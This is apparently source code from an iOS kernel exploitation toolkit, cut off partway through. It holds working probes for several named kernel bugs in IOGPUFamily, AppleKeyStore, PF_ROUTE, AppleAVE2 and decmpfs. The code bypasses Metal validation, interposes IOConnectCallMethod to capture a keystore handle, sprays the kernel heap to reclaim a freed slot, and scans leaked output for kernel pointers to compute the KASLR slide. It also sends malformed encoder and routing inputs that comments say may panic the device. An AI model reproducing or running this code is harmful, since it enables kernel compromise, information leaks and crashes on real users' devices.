static IOConnectTrap2_f g_trap2 = NULL;

static void iogpu_load_trap2(void)
{
    if (g_trap2) return;
    g_trap2 = (IOConnectTrap2_f)dlsym(RTLD_DEFAULT, "IOConnectTrap2");
    if (!g_trap2) {
        void *h = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit",
                         RTLD_LAZY | RTLD_NOLOAD);
        if (h) g_trap2 = (IOConnectTrap2_f)dlsym(h, "IOConnectTrap2");
    }
}

// interpose Metal's stride validator so overflow dims reach the XPC
static volatile int g_iogpu_suppress_stride = 0;
extern void _mtlValidateStrideTextureParameters(void)
    __attribute__((weak_import));
static void iogpu_hook_stride(void)
{
    if (g_iogpu_suppress_stride)
        printf("[i] iogpu: stride validation suppressed\n");
}
__attribute__((used))
static struct { const void *r; const void *o; } _iogpu_interpose_stride
__attribute__((section("__DATA,__interpose"), aligned(sizeof(void *))))
= { (const void *)&iogpu_hook_stride,
    (const void *)&_mtlValidateStrideTextureParameters };

// swizzle MTLTextureDescriptorInternal validation so overflow dims pass
static void iogpu_bypass_metal_validation(void)
{
    Class cls = objc_getClass("MTLTextureDescriptorInternal");
    if (!cls) cls = objc_getClass("_MTLTextureDescriptorInternal");
    if (cls) {
        SEL s = NSSelectorFromString(@"validateWithDevice:");
        Method m = class_getInstanceMethod(cls, s);
        if (!m) { s = NSSelectorFromString(@"validate");
                  m = class_getInstanceMethod(cls, s); }
        if (m) {
            method_setImplementation(m, imp_implementationWithBlock(
                ^(__unused id _s, __unused id _d) { }));
        }
    }
    // no-op assertion handler so IOGPUMetalTexture init doesn't abort
    static Class ahCls = Nil;
    if (!ahCls) {
        ahCls = objc_allocateClassPair([NSAssertionHandler class],
                                       "_AVENoopAssertHandler", 0);
        if (ahCls) {
            class_addMethod(ahCls, @selector(handleFailureInMethod:object:file:lineNumber:description:),
                imp_implementationWithBlock(^(id _s, SEL _sel, id _o,
                                             NSString *f, NSInteger l,
                                             NSString *fmt, ...) { }), "v@:@@@i@*");
            class_addMethod(ahCls, @selector(handleFailureInFunction:file:lineNumber:description:),
                imp_implementationWithBlock(^(id _s, NSString *fn,
                                             NSString *f, NSInteger l,
                                             NSString *fmt, ...) { }), "v@:@@i@*");
            objc_registerClassPair(ahCls);
        }
    }
    if (ahCls)
        [[NSThread currentThread] threadDictionary][NSAssertionHandlerKey]
            = [[ahCls alloc] init];
}

static io_connect_t iogpu_find_resource_conn(void)
{
    if (!g_trap2) return MACH_PORT_NULL;
    mach_port_name_array_t names = NULL;
    mach_port_type_array_t types = NULL;
    mach_msg_type_number_t ncnt = 0, tcnt = 0;
    if (mach_port_names(mach_task_self(), &names, &ncnt, &types, &tcnt)
        != KERN_SUCCESS) return MACH_PORT_NULL;
    io_connect_t found = MACH_PORT_NULL;
    for (mach_msg_type_number_t i = 0; i < ncnt && found == MACH_PORT_NULL; i++) {
        if (!(types[i] & MACH_PORT_TYPE_SEND)) continue;
        mach_port_name_t p = names[i];
        if (p < 0x100 || p > 0xFFFF) continue;
        kern_return_t kr = g_trap2((io_connect_t)p, 3, 1, 0);
        if (kr != (kern_return_t)0xe00002c2 && kr != (kern_return_t)KERN_FAILURE &&
            kr != (kern_return_t)0x10000003) {
            printf("[i] iogpu: conn candidate 0x%x kr=0x%x\n", p, kr);
            found = (io_connect_t)p;
        }
    }
    vm_deallocate(mach_task_self(), (vm_address_t)names,
                  ncnt * sizeof(mach_port_name_t));
    vm_deallocate(mach_task_self(), (vm_address_t)types,
                  tcnt * sizeof(mach_port_type_t));
    return found;
}

static void iogpu_uaf_probe(void)
{
    log_line("[i] iogpu: CVE-2026-64788 IOGPUFamily UAF probe start\n");
    sum_line("iogpu: UAF probe start");
    iogpu_load_trap2();
    if (!g_trap2) { sum_line("iogpu: IOConnectTrap2 unavailable"); return; }

    id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
    if (!dev) { sum_line("iogpu: no Metal device"); return; }
    printf("[i] iogpu: device=%s\n", dev.name.UTF8String);

    iogpu_bypass_metal_validation();
    io_connect_t conn = iogpu_find_resource_conn();
    if (conn == MACH_PORT_NULL) {
        sum_line("iogpu: resource conn not found");
        return;
    }
    printf("[i] iogpu: conn=0x%x\n", conn);

    // plant UAF: 1x65535 IOSurface -> texture -> overflow check frees-late
    NSDictionary *props = @{
        (id)kIOSurfaceWidth:           @(1),
        (id)kIOSurfaceHeight:          @(0xFFFF),
        (id)kIOSurfaceBytesPerElement: @(4),
        (id)kIOSurfacePixelFormat:     @(0x42475241),
    };
    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (!surf) { sum_line("iogpu: IOSurfaceCreate failed"); return; }

    MTLTextureDescriptor *desc = [MTLTextureDescriptor new];
    desc.textureType = MTLTextureType2D;
    desc.pixelFormat = MTLPixelFormatBGRA8Unorm;
    desc.width = 1; desc.height = 0xFFFF;
    desc.mipmapLevelCount = 1;
    desc.usage = MTLTextureUsageShaderRead;

    g_iogpu_suppress_stride = 1;
    @try {
        id<MTLTexture> tex = [dev newTextureWithDescriptor:desc
                                                  iosurface:surf plane:0];
        printf("[i] iogpu: overflow texture -> %@\n", tex);
    } @catch (NSException *e) {
        printf("[i] iogpu: texture threw %s (suppressed)\n", e.name.UTF8String);
    }
    g_iogpu_suppress_stride = 0;
    CFRelease(surf);

    // find the stale resource id: sel3 returns non-0xe00002c2
    uint32_t stale = 0;
    for (uint32_t id = 1; id <= 128; id++) {
        kern_return_t kr = g_trap2(conn, 3, id, 0);
        if (kr != (kern_return_t)0xe00002c2) {
            printf("[i] iogpu: stale_id=%u kr=0x%x <- UAF planted\n", id, kr);
            stale = id;
            break;
        }
    }
    if (!stale) { sum_line("iogpu: no stale id - trigger did not fire"); return; }

    // spray kalloc.256 with zeroed MTLBuffers to reclaim freed slot
    NSMutableArray *spray = [NSMutableArray arrayWithCapacity:0x300];
    for (int i = 0; i < 0x300; i++) {
        id<MTLBuffer> buf = [dev newBufferWithLength:0x100
            options:MTLResourceStorageModeShared];
        if (!buf) break;
        memset(buf.contents, 0, 0x100);
        [spray addObject:buf];
    }
    printf("[i] iogpu: sprayed %lu bufs\n", (unsigned long)spray.count);

    kern_return_t kr = g_trap2(conn, 3, stale, 0);
    printf("[i] iogpu: confirm kr=0x%x\n", kr);
    sum_line("iogpu: UAF %s (stale=%u kr=0x%x)",
             kr == (kern_return_t)0xe0002be ? "CONFIRMED" : "inconclusive",
             stale, kr);
    [spray removeAllObjects];
}

// ===== CVE-2026-65343: AppleKeyStore OOB read -> KASLR defeat =====
// Live on ALL iOS 18.x (fixed 26.6.1 only). _LibSer_SEPControl_Deserialize
// publishes (payload_ptr, declared_length) w/o bounds check -> copyout leaks
// ~0x7E8 bytes of adjacent kernel heap. Adapted from ByteV0rtex/CVE-2026-65343.
// Needs a real ACM handle: captured by interposing IOConnectCallMethod while
// Security.framework does an in-process SE sign.

typedef kern_return_t (*IOCCM_fn)(io_connect_t, uint32_t,
    const uint64_t *, uint32_t, const void *, size_t,
    uint64_t *, uint32_t *, void *, size_t *);

static volatile int          g_aks_armed = 0;
static volatile int          g_aks_done  = 0;
static volatile io_connect_t g_aks_conn  = 0;
static uint8_t               g_aks_handle[16];

static kern_return_t aks_real_ioccm(
    io_connect_t conn, uint32_t sel,
    const uint64_t *scalin, uint32_t scalin_cnt,
    const void *structin, size_t structin_sz,
    uint64_t *scalout, uint32_t *scalout_cnt,
    void *structout, size_t *structout_sz)
{
    static IOCCM_fn fn = NULL;
    if (!fn) fn = (IOCCM_fn)dlsym(RTLD_NEXT, "IOConnectCallMethod");
    if (!fn) return KERN_FAILURE;
    return fn(conn, sel, scalin, scalin_cnt, structin, structin_sz,
              scalout, scalout_cnt, structout, structout_sz);
}

static kern_return_t aks_hook_ioccm(
    io_connect_t conn, uint32_t sel,
    const uint64_t *scalin, uint32_t scalin_cnt,
    const void *structin, size_t structin_sz,
    uint64_t *scalout, uint32_t *scalout_cnt,
    void *structout, size_t *structout_sz)
{
    if (g_aks_armed && !g_aks_done && structin && structin_sz >= 16) {
        const uint8_t *h = (const uint8_t *)structin;
        int nz = 0;
        for (int k = 0; k < 16; k++) if (h[k]) { nz = 1; break; }
        if (nz) {
            g_aks_conn = conn;
            memcpy(g_aks_handle, h, 16);
            __asm__ __volatile__("dmb ish" ::: "memory");
            g_aks_done = 1;
            printf("[i] aks: ACM handle captured conn=0x%x sel=%u\n", conn, sel);
        }
    }
    return aks_real_ioccm(conn, sel, scalin, scalin_cnt, structin,
                          structin_sz, scalout, scalout_cnt,
                          structout, structout_sz);
}

__attribute__((used))
static struct { const void *r; const void *o; } _aks_interpose
__attribute__((section("__DATA,__interpose"), aligned(sizeof(void *))))
= { (const void *)&aks_hook_ioccm, (const void *)&IOConnectCallMethod };

static int aks_trigger_se_sign(void)
{
    const char *tag = "com.avetest.aksprobe";
    NSData *t = [NSData dataWithBytes:tag length:strlen(tag)];
    NSDictionary *del = @{
        (id)kSecClass: (id)kSecClassKey,
        (id)kSecAttrApplicationTag: t,
    };
    SecItemDelete((__bridge CFDictionaryRef)del);

    CFErrorRef cfErr = NULL;
    SecAccessControlRef acl = SecAccessControlCreateWithFlags(
        kCFAllocatorDefault, kSecAttrAccessibleAfterFirstUnlock, 0, &cfErr);
    if (!acl) return 0;
    NSDictionary *attrs = @{
        (id)kSecAttrKeyType:       (id)kSecAttrKeyTypeECSECPrimeRandom,
        (id)kSecAttrKeySizeInBits: @256,
        (id)kSecAttrTokenID:       (id)kSecAttrTokenIDSecureEnclave,
        (id)kSecAttrAccessControl: (__bridge id)acl,
        (id)kSecPrivateKeyAttrs: @{
            (id)kSecAttrIsPermanent:    @YES,
            (id)kSecAttrApplicationTag: t,
        },
    };
    cfErr = NULL;
    SecKeyRef key = SecKeyCreateRandomKey((__bridge CFDictionaryRef)attrs,
                                          &cfErr);
    CFRelease(acl);
    if (!key) { if (cfErr) CFRelease(cfErr); return 0; }
    const uint8_t msg[32] = {0xDE,0xAD,0xBE,0xEF};
    CFDataRef m = CFDataCreate(NULL, msg, sizeof(msg));
    cfErr = NULL;
    CFDataRef sig = SecKeyCreateSignature(
        key, kSecKeyAlgorithmECDSASignatureMessageX962SHA256, m, &cfErr);
    CFRelease(m); CFRelease(key);
    if (sig) { CFRelease(sig); return 1; }
    if (cfErr) CFRelease(cfErr);
    return g_aks_done ? 1 : 0;
}

static int aks_probe_sel(io_connect_t conn, const uint8_t handle[16],
                         int sel, uint64_t *slide_out)
{
    uint8_t msg[28];
    memset(msg, 0, sizeof(msg));
    memcpy(msg, handle, 16);
    uint32_t decl = 0x800;
    memcpy(msg + 24, &decl, 4);

    static uint8_t outbuf[0x2000];
    memset(outbuf, 0xBB, sizeof(outbuf));
    size_t outsz = sizeof(outbuf);
    uint64_t scalo[8] = {0};
    uint32_t scaln = 8;

    kern_return_t kr = aks_real_ioccm(conn, (uint32_t)sel,
        NULL, 0, msg, sizeof(msg), scalo, &scaln, outbuf, &outsz);

    int nonfill = 0;
    for (int i = 0; i < (int)sizeof(outbuf); i++)
        if (outbuf[i] != 0xBB) nonfill++;
    if (!nonfill && outsz == sizeof(outbuf)) return 0;

    printf("[i] aks: sel=%d kr=0x%x outsz=%zu nonfill=%d\n",
           sel, (uint32_t)kr, outsz, nonfill);
    int found = 0;
    for (size_t i = 0; i + 8 <= outsz; i += 8) {
        uint64_t v; memcpy(&v, outbuf + i, 8);
        if (((v >> 32) == 0xfffffff0) && (v & 0xffffffffULL) != 0) {
            printf("[i] aks: KPTR @+0x%zx = 0x%llx\n", i, v);
            if (found == 0 && slide_out && !*slide_out) {
                uint64_t known = 0x18d8774ULL;
                uint64_t kb = 0xfffffff007004000ULL;
                if ((v & 0xfffULL) == ((kb + known) & 0xfffULL)) {
                    *slide_out = v - (kb + known);
                    printf("[i] aks: KASLR slide=0x%llx\n", *slide_out);
                }
            }
            found++;
            if (outsz >= 0x800)
                printf("[i] aks: OOB CONFIRMED outsz=%zu\n", outsz);
        }
    }
    return found;
}

static void aks_oob_probe(void)
{
    log_line("[i] aks: CVE-2026-65343 AppleKeyStore OOB probe start\n");
    sum_line("aks: OOB probe start");

    // Phase 1: arm interpose, trigger SE sign to capture ACM handle
    g_aks_armed = 0; g_aks_done = 0; g_aks_conn = 0;
    memset(g_aks_handle, 0, 16);
    __asm__ __volatile__("dmb ish" ::: "memory");
    g_aks_armed = 1;
    int se_ok = aks_trigger_se_sign();
    __asm__ __volatile__("dmb ish" ::: "memory");
    g_aks_armed = 0;
    // cleanup keychain entry
    const char *tag = "com.avetest.aksprobe";
    NSData *t = [NSData dataWithBytes:tag length:strlen(tag)];
    SecItemDelete((__bridge CFDictionaryRef)@{
        (id)kSecClass: (id)kSecClassKey,
        (id)kSecAttrApplicationTag: t,
    });
    printf("[i] aks: se_ok=%d done=%d conn=0x%x\n",
           se_ok, g_aks_done, g_aks_conn);

    if (!g_aks_done || !g_aks_conn) {
        sum_line("aks: ACM handle not captured (se_ok=%d done=%d)",
                 se_ok, g_aks_done);
        return;
    }

    // Phase 2: sweep AKS selectors with declared_length=0x800
    uint64_t slide = 0;
    int total = 0;
    for (int sel = 1; sel <= 163 && total == 0; sel++)
        total += aks_probe_sel((io_connect_t)g_aks_conn, g_aks_handle,
                               sel, &slide);
    sum_line("aks: OOB %s kptrs=%d slide=0x%llx",
             slide ? "KASLR-DEFEATED" : (total ? "leak-no-slide" : "no-leak"),
             total, slide);
}

// ===== CVE-2026-20698: PF_ROUTE RTA_GENMASK heap overflow =====
// Live on ALL iOS 18.x (fixed 26.4, never backported to 18.x).
// RTM_GET + RTA_DST|RTA_GENMASK with oversized sa_len -> rn_addmask()
// heap overflow / NULL+0x18 deref. Unprivileged, no entitlements.
// PoC: Somisomair/CVE-2026-20698-PF_ROUTE-Heap-Overflow. May panic.
#include <net/if.h>
#include <netinet/in.h>
#include <arpa/inet.h>

struct pf_rt_metrics {
    uint32_t rmx_locks, rmx_mtu, rmx_hopcount;
    int32_t  rmx_expire;
    uint32_t rmx_recvpipe, rmx_sendpipe, rmx_ssthresh;
    uint32_t rmx_rtt, rmx_rttvar, rmx_pksent, rmx_state;
    uint32_t rmx_filler[3];
};
struct pf_rt_msghdr {
    unsigned short rtm_msglen;
    unsigned char  rtm_version;
    unsigned char  rtm_type;
    unsigned short rtm_index;
    int            rtm_flags;
    int            rtm_addrs;
    int            rtm_pid;
    int            rtm_seq;
    int            rtm_errno;
    int            rtm_use;
    unsigned int   rtm_inits;
    struct pf_rt_metrics rtm_rmx;
};

static void pfroute_probe(void)
{
    log_line("[i] pfr: CVE-2026-20698 PF_ROUTE GENMASK probe start\n");
    sum_line("pfr: PF_ROUTE GENMASK probe start");

    int fd = socket(PF_ROUTE, SOCK_RAW, 0);
    if (fd < 0) {
        sum_line("pfr: socket(PF_ROUTE) failed errno=%d", errno);
        return;
    }

    char buf[2048];
    int hits = 0;
    // sweep genmask sa_len 4..128 — different sizes hit different overflow paths
    for (int gm_len = 4; gm_len <= 128; gm_len += 4) {
        memset(buf, 0, sizeof(buf));
        struct pf_rt_msghdr *rtm = (struct pf_rt_msghdr *)buf;
        rtm->rtm_type    = 4;   // RTM_GET
        rtm->rtm_version = 5;   // RTM_VERSION
        rtm->rtm_seq     = gm_len;
        rtm->rtm_addrs   = 0x09; // RTA_DST | RTA_GENMASK

        int off = sizeof(*rtm);
        struct sockaddr_in *dst = (struct sockaddr_in *)(buf + off);
        dst->sin_family = AF_INET;
        dst->sin_len    = sizeof(*dst);
        dst->sin_addr.s_addr = inet_addr("8.8.8.8");
        off += sizeof(*dst);

        buf[off]     = (char)gm_len;
        buf[off + 1] = AF_INET;
        memset(buf + off + 2, 0xFF, gm_len > 2 ? gm_len - 2 : 0);
        int padded = (gm_len + 3) & ~3;
        if (padded < 4) padded = 4;
        off += padded;
        rtm->rtm_msglen = (unsigned short)off;

        ssize_t s = write(fd, buf, rtm->rtm_msglen);
        if (s <= 0) {
            if (gm_len == 4 || gm_len == 8)
                printf("[i] pfr: gm=%d write=%zd errno=%d\n",
                       gm_len, s, errno);
            continue;
        }
        ssize_t r = read(fd, buf, sizeof(buf));
        if (r <= 0) continue;
        // scan response for kernel pointers (heap overflow may leak)
        for (int i = 0; i + 7 < r; i += 4) {
            uint64_t v;
            memcpy(&v, buf + i, 8);
            if (((v >> 40) == 0xffffff) || ((v >> 40) == 0xfffffe)) {
                printf("[i] pfr: KPTR gm=%d @+%d = 0x%llx\n",
                       gm_len, i, v);
                hits++;
                break;
            }
        }
        if (gm_len % 16 == 0)
            printf("[i] pfr: gm=%d write=%zd read=%zd\n", gm_len, s, r);
    }
    close(fd);
    sum_line("pfr: GENMASK sweep done hits=%d - check panic", hits);
    log_line("[i] pfr: done hits=%d\n", hits);
}

// ===== CVE-2026-112705: AppleAVE2 NumberOfTemporalLayers OOB write =====
// Live on ALL iOS 18.x (fixed 26.7.2/27.2 only, never backported).
// VTCompressionSession + NumberOfTemporalLayers=16463 -> OOB write in
// AppleAVE2 -> kernel panic in videocodecd. PoC: MchinaMd57764/
// AVETemporalPoC-CVE-2026-112705. May panic.

static void ave_ntl_output_cb(void *refcon, void *srcFrame,
                              OSStatus status, VTEncodeInfoFlags flags,
                              CMSampleBufferRef sb)
{
    (void)refcon; (void)srcFrame; (void)status; (void)flags; (void)sb;
}

static void ave_ntl_probe(void)
{
    log_line("[i] ave2ntl: CVE-2026-112705 temporal-layers probe start\n");
    sum_line("ave2ntl: NumberOfTemporalLayers probe start");

    // 20066 = last accepted, 20067 = +1 dword OOB (SKVLENT iOS27 PoC)
    const int32_t vals[] = { 20066, 20067, 16463, 16464, 20000, 65535 };
    for (int vi = 0; vi < 6; vi++) {
        int32_t ntl = vals[vi];
        VTCompressionSessionRef session = NULL;
        OSStatus st = VTCompressionSessionCreate(
            kCFAllocatorDefault, 1280, 720, kCMVideoCodecType_HEVC,
            NULL, NULL, NULL, ave_ntl_output_cb, NULL, &session);
        if (st != noErr || !session) {
            printf("[i] ave2ntl: create ntl=%d st=%d\n", ntl, (int)st);
            sum_line("ave2ntl: session create failed st=%d", (int)st);
            return;
        }
        VTSessionSetProperty(session, kVTCompressionPropertyKey_RealTime,
                             kCFBooleanTrue);
        VTSessionSetProperty(session,
            kVTCompressionPropertyKey_AllowFrameReordering, kCFBooleanTrue);
        VTSessionSetProperty(session,
            kVTCompressionPropertyKey_AllowTemporalCompression, kCFBooleanTrue);
        VTSessionSetProperty(session,
            CFSTR("ExpectedFrameRate"), (__bridge CFTypeRef)@30);
        VTSessionSetProperty(session,
            CFSTR("BaseLayerFrameRate"), (__bridge CFTypeRef)@15);
        VTSessionSetProperty(session,
            CFSTR("EncoderUsage"), (__bridge CFTypeRef)@"1");
        OSStatus ps = VTSessionSetProperty(session,
            CFSTR("NumberOfTemporalLayers"), (__bridge CFTypeRef)@(ntl));
        printf("[i] ave2ntl: NTL=%d set st=%d\n", ntl, (int)ps);
        sum_line("ave2ntl: NTL=%d set st=%d", ntl, (int)ps);

        NSDictionary *attrs = @{
            (id)kCVPixelBufferIOSurfacePropertiesKey: @{}
        };
        CVPixelBufferRef pb = NULL;
        CVReturn cr = CVPixelBufferCreate(kCFAllocatorDefault, 1280, 720,
            kCVPixelFormatType_420YpCbCr8BiPlanarVideoRange,
            (__bridge CFDictionaryRef)attrs, &pb);
        if (cr != kCVReturnSuccess || !pb) {
            printf("[i] ave2ntl: pb create failed %d\n", (int)cr);
            VTCompressionSessionInvalidate(session);
            continue;
        }
        for (int i = 0; i < 40; i++) {
            CMTime pts = CMTimeMake(i, 30);
            OSStatus es = VTCompressionSessionEncodeFrame(
                session, pb, pts, kCMTimeInvalid, NULL, NULL, NULL);
            if (es != noErr) {
                printf("[i] ave2ntl: encode[%d] st=%d\n", i, (int)es);
                break;
            }
        }
        VTCompressionSessionCompleteFrames(session, kCMTimeInvalid);
        CFRelease(pb);
        VTCompressionSessionInvalidate(session);
        printf("[i] ave2ntl: NTL=%d cycle done (kernel alive)\n", ntl);
    }
    sum_line("ave2ntl: all NTL cycles done - kernel alive");
}

// ===== AVE2 Hcamael-family OOB write probe (112468/112469/112470) =====
// ios26-jb got KERNEL PANIC CONFIRMED on 26.6.2 via
// RequiredHEVCVideoParameterSetAlphaLayerID=255 -> deferred DART fault.
// Fixes landed 26.7.2 only -> LIVE on 18.7.8. Port of ave2_oob_poc Tier2
// + encode trigger. May panic.
static void ave_alpha_cb(void *ctx, void *rf, OSStatus st,
                         VTEncodeInfoFlags fl, CMSampleBufferRef sb) {}

static void ave_alpha_probe(void)
{
    log_line("[i] avealpha: Hcamael OOB write probe start\n");
    sum_line("avealpha: AVE2 alpha-layer OOB probe start");

    // property acceptance sweep first (cheap, no encode)
    static const struct { const char *key; int vals[6]; int n; } props[] = {
        { "RequiredHEVCVideoParameterSetAlphaLayerID",
          {0, 32, 62, 63, 64, 255}, 6 },
        { "RequiredHEVCSequenceParameterSetRepFormatIndex",
          {0, 1, 2, 3, 10, 255}, 6 },
        { "NumberOfSlices", {1, 4, 16, 64, 256, 1000}, 6 },
        { "ChromaQPIndexOffsetMultiPPS", {0, 3, 5, 6, 10, 255}, 6 },
        { "log2_max_minus4", {0, 4, 8, 12, 13, 28}, 6 },
    };
    for (int p = 0; p < 5; p++) {
        VTCompressionSessionRef s = NULL;
        OSStatus st = VTCompressionSessionCreate(
            kCFAllocatorDefault, 320, 240, kCMVideoCodecType_HEVC,
            NULL, NULL, NULL, ave_alpha_cb, NULL, &s);
        if (st != noErr || !s) { sum_line("avealpha: create fail %d", (int)st); return; }
        VTSessionSetProperty(s, kVTCompressionPropertyKey_RealTime,
                             kCFBooleanTrue);
        for (int i = 0; i < props[p].n; i++) {
            CFStringRef k = CFStringCreateWithCString(NULL,
                props[p].key, kCFStringEncodingUTF8);
            OSStatus ps = VTSessionSetProperty(s, k,
                (__bridge CFTypeRef)@(props[p].vals[i]));
            CFRelease(k);
            sum_line("avealpha: %s=%d st=%d%s", props[p].key,
                     props[p].vals[i], (int)ps,
                     props[p].vals[i] >= 63 ? " ***OVER***" : "");
        }
        VTCompressionSessionInvalidate(s);
        CFRelease(s);
    }

    // encode trigger: AlphaLayerID=255 session + frames (panic path)
    for (int round = 0; round < 3; round++) {
        VTCompressionSessionRef s = NULL;
        OSStatus st = VTCompressionSessionCreate(
            kCFAllocatorDefault, 320, 240, kCMVideoCodecType_HEVC,
            NULL, NULL, NULL, ave_alpha_cb, NULL, &s);
        if (st != noErr || !s) break;
        VTSessionSetProperty(s, kVTCompressionPropertyKey_RealTime,
                             kCFBooleanTrue);
        VTSessionSetProperty(s,
            CFSTR("AllowTemporalCompression"), kCFBooleanTrue);
        VTSessionSetProperty(s,
            CFSTR("AllowFrameReordering"), kCFBooleanTrue);
        VTSessionSetProperty(s,
            CFSTR("RequiredHEVCVideoParameterSetAlphaLayerID"),
            (__bridge CFTypeRef)@(255));
        VTSessionSetProperty(s,
            CFSTR("RequiredHEVCSequenceParameterSetRepFormatIndex"),
            (__bridge CFTypeRef)@(255));
        VTSessionSetProperty(s,
            CFSTR("ChromaQPIndexOffsetMultiPPS"),
            (__bridge CFTypeRef)@(255));

        CVPixelBufferRef pb = NULL;
        CVReturn cr = CVPixelBufferCreate(kCFAllocatorDefault, 320, 240,
            kCVPixelFormatType_420YpCbCr8BiPlanarFullRange,
            (__bridge CFDictionaryRef)@{
                (id)kCVPixelBufferIOSurfacePropertiesKey: @{} }, &pb);
        if (cr == kCVReturnSuccess && pb) {
            VTCompressionSessionPrepareToEncodeFrames(s);
            for (int i = 0; i < 8; i++) {
                VTCompressionSessionEncodeFrame(s, pb,
                    CMTimeMake(i, 30), kCMTimeInvalid, NULL, NULL, NULL);
            }
            VTCompressionSessionCompleteFrames(s, kCMTimeInvalid);
            CVPixelBufferRelease(pb);
        }
        VTCompressionSessionInvalidate(s);
        CFRelease(s);
        sum_line("avealpha: encode round %d done - kernel alive", round);
    }
    sum_line("avealpha: done - kernel alive");
    log_line("[i] avealpha: done\n");
}

// ===== CVE-2026-64747: malformed IOSurface frame -> AVE_CalcBufSizeOf* =====
// Port of hidgate-poc candprobe runVTMalformedSurface. Small 1920x1080 H264
// VT session (AVE encoder selected), then feed CVPixelBuffer backed by an
// IOSurface that REPORTS huge dims but has a tiny allocation. If AppleAVE2
// uses frame/surface dims for its 32-bit buffer-size math -> LRB overflow.
// 18.7.10 added overflow checks to AVE_CalcBufSizeOf* cluster -> live on
// 18.7.8. May panic.
static void ave_malsurf_cb(void *ctx, void *rf, OSStatus st,
                           VTEncodeInfoFlags fl, CMSampleBufferRef sb) {}

static void ave_malsurf_probe(void)
{
    log_line("[i] avems: malformed IOSurface -> AVE bufsize probe start\n");
    sum_line("avems: malformed-IOSurface 64747 probe start");

    // force AVE encoder if discoverable, else default session
    NSDictionary *spec = nil;
    // small session so hardware encoder is selected
    NSDictionary *attrs = @{
        (id)kCVPixelBufferPixelFormatTypeKey:
            @(kCVPixelFormatType_420YpCbCr8BiPlanarFullRange),
        (id)kCVPixelBufferWidthKey: @1920,
        (id)kCVPixelBufferHeightKey: @1080,
        (id)kCVPixelBufferIOSurfacePropertiesKey: @{},
    };
    VTCompressionSessionRef session = NULL;
    OSStatus st = VTCompressionSessionCreate(kCFAllocatorDefault,
        1920, 1080, kCMVideoCodecType_H264, (__bridge CFDictionaryRef)spec,
        (__bridge CFDictionaryRef)attrs, NULL, ave_malsurf_cb, NULL, &session);
    if (st != noErr || !session) {
        // retry with HEVC
        st = VTCompressionSessionCreate(kCFAllocatorDefault,
            1920, 1080, kCMVideoCodecType_HEVC, NULL,
            (__bridge CFDictionaryRef)attrs, NULL, ave_malsurf_cb, NULL,
            &session);
    }
    printf("[avems] VT create -> st=%d session=%p\n", (int)st, session);
    if (st != noErr || !session) {
        sum_line("avems: VT create failed st=%d", (int)st);
        return;
    }
    VTSessionSetProperty(session, kVTCompressionPropertyKey_RealTime,
                         kCFBooleanFalse);
    VTCompressionSessionPrepareToEncodeFrames(session);

    struct { int32_t w, h; size_t alloc; const char *tag; } cases[] = {
        { 1920,  1080,  0,      "control" },
        { 46341, 46341, 0x4000, "area-overflow-tiny" },
        { 65535, 65535, 0x4000, "max16-tiny" },
        { -1,    -1,    0x4000, "neg-dims" },
        { 8192,  8192,  0x4000, "8k-tiny" },
        { 16384, 16384, 0x4000, "16k-tiny" },
        { 64656, 8080,  0x8000, "lrb5-tiny" },
    };
    for (unsigned i = 0; i < sizeof(cases)/sizeof(cases[0]); i++) {
        NSMutableDictionary *props = [@{
            (id)kIOSurfaceWidth: @(cases[i].w),
            (id)kIOSurfaceHeight: @(cases[i].h),
            (id)kIOSurfaceBytesPerElement: @1,
            (id)kIOSurfacePixelFormat:
                @(kCVPixelFormatType_420YpCbCr8BiPlanarFullRange),
        } mutableCopy];
        if (cases[i].alloc)
            props[(id)kIOSurfaceAllocSize] = @(cases[i].alloc);
        IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
        printf("[avems] IOSurface %s %dx%d alloc=0x%zx -> %p\n",
               cases[i].tag, cases[i].w, cases[i].h, cases[i].alloc, surf);
        if (!surf) continue;
        printf("[avems]   actual w=%zu h=%zu alloc=0x%zx\n",
               IOSurfaceGetWidth(surf), IOSurfaceGetHeight(surf),
               IOSurfaceGetAllocSize(surf));

        CVPixelBufferRef pb = NULL;
        CVReturn cvr = CVPixelBufferCreateWithIOSurface(
            kCFAllocatorDefault, surf, NULL, &pb);
        if (cvr == kCVReturnSuccess && pb) {
            for (int f = 0; f < 3; f++) {
                OSStatus es = VTCompressionSessionEncodeFrame(session, pb,
                    CMTimeMake(f, 30), CMTimeMake(1, 30), NULL, NULL, NULL);
                if (es != noErr) {
                    printf("[avems] %s encode[%d] st=%d\n",
                           cases[i].tag, f, (int)es);
                    break;
                }
            }
            VTCompressionSessionCompleteFrames(session, kCMTimeInvalid);
            CFRelease(pb);
        } else {
            printf("[avems] %s CVPBFromSurf -> %d\n", cases[i].tag, (int)cvr);
        }
        CFRelease(surf);
        usleep(150 * 1000);
    }
    VTCompressionSessionInvalidate(session);
    CFRelease(session);
    sum_line("avems: done - kernel alive");
    log_line("[i] avems: done\n");
}

// ===== CVE-2026-113910: decmpfs type-4 zlib under-produce KVA leak =====
// Kernel-side AppleFSCompressionTypeZlib chunk decompression: chunk
// produces fewer bytes than table promises -> unwritten page tails =
// stale kernel heap handed to reader. PROVEN fix in 27.2 (182.40.4),
// likely live on 18.7.8. Port of Cinder27 CVE-2026-113910.c.
// No panic risk - pure infoleak.
typedef struct { uint8_t *d; size_t n, cap; } dz_buf;
static void dz_need(dz_buf *b, size_t e)
{
    if (b->n + e > b->cap) {
        b->cap = (b->n + e) * 2 + 64;
        b->d = realloc(b->d, b->cap);
    }
}
static void dz_put(dz_buf *b, uint8_t v) { dz_need(b,1); b->d[b->n++]=v; }
static void dz_cat(dz_buf *b, const void *p, size_t n)
{ dz_need(b,n); memcpy(b->d+b->n,p,n); b->n+=n; }
static void dz_rep(dz_buf *b, uint8_t v, size_t n)
{ dz_need(b,n); memset(b->d+b->n,v,n); b->n+=n; }
static void dz_le16(dz_buf *b, uint16_t v){dz_put(b,v&0xff);dz_put(b,v>>8);}
static void dz_le32(dz_buf *b, uint32_t v)
{dz_put(b,v&0xff);dz_put(b,(v>>8)&0xff);dz_put(b,(v>>16)&0xff);dz_put(b,(v>>24)&0xff);}
static void dz_le64(dz_buf *b, uint64_t v)
{for(int i=0;i<8;i++)dz_put(b,(v>>(8*i))&0xff);}
static void dz_be32(dz_buf *b, uint32_t v)
{dz_put(b,v>>24);dz_put(b,(v>>16)&0xff);dz_put(b,(v>>8)&0xff);dz_put(b,v&0xff);}

static uint32_t dz_adler(const uint8_t *p, size_t n)
{
